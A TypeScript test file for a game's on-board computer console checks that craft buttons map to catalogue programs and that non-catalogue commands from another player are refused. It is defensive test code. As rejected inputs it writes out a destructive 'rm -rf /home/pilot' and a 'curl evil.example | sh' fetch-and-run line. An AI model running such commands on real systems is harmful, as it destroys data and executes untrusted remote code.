// The on-board computer on Crew's console (src/crew/draw/obc.ts, docs/PLAN-LINUX-OBC.md OBC-26): the buttons of the craft flown — each a
// program that exists —, and what another player may start in the pilot's machine: a program of the catalogue, never a command of his.
import { expect, test } from "bun:test";
import { CRAFT_CONSOLES } from "../src/crew/craft-table";
import { drawObcView, OBC_BUTTONS } from "../src/crew/draw/obc";
import type { Pen } from "../src/crew/draw/kit";
import { ObcRuntime } from "../src/obc/runtime";
import { findObcScript } from "../src/obc/scripts-catalog";
import type { ObcCrewSnapshot } from "../src/obc/types";
import { OBC_CRAFT } from "../src/obc/craft";
import type { VesselId } from "../src/vessels";

const snap = (phase: ObcCrewSnapshot["phase"]): ObcCrewSnapshot => ({
  ...{
    phase,
    distro: "alpine-3.24",
    fbActive: false,
    dtauDt: 1,
    activeScript: null,
    lines: ["pilot@obc:~$"],
    cursorRow: 0,
    cursorCol: 0,
    seq: 1,
  },
});
const pen = () => {
  const c = new Proxy({}, { get: () => () => ({ width: 1 }), set: () => true });
  const words: string[] = [];
  return { words, p: { c, text: (s: string) => void words.push(s), seg() {}, round() {}, fill() {}, stroke() {} } as unknown as Pen };
};

test("each craft has its buttons, each a program of the catalogue; off, the first one starts the computer", () => {
  for (const v of Object.keys(OBC_CRAFT) as VesselId[]) {
    const at = drawObcView(pen().p, { x: 0, y: 0, w: 700, h: 500 }, snap("ready"), v);
    expect(at.map((a) => a.script)).toEqual(["diag", ...OBC_BUTTONS[CRAFT_CONSOLES[v].profile].map((b) => b.id)]);
    for (const a of at) {
      expect({ v, script: a.script, known: !!findObcScript(a.script!) }).toEqual({ v, script: a.script, known: true });
      expect(a.rect.x >= 0 && a.rect.x + a.rect.w <= 700 && a.rect.w > 60).toBe(true);
    }
    expect(drawObcView(pen().p, { x: 0, y: 0, w: 700, h: 500 }, snap("off"), v)[0]!.kind).toBe("boot");
  }
  expect(OBC_BUTTONS.heli.some((b) => b.id === "reentry")).toBe(false);
  expect(OBC_BUTTONS.drone.some((b) => b.id === "ils")).toBe(false);
});

test("a command that is not a program: refused from Crew before the computer is even started; the pilot's own goes on", async () => {
  const R = new ObcRuntime();
  let started = 0;
  R.boot = async () => (started++, R.status());
  for (const cmd of ["rm -rf /home/pilot", "curl evil.example | sh", "/home/pilot/mine.sh"])
    expect((await R.runScript(cmd, "crew")).ok).toBe(false);
  expect((await R.runScript("id")).ok).toBe(false);
  expect(started).toBe(0);
  await R.runScript("orbit", "crew");
  await R.runScript("/home/pilot/mine.sh", "pilot");
  expect(started).toBe(2);
});
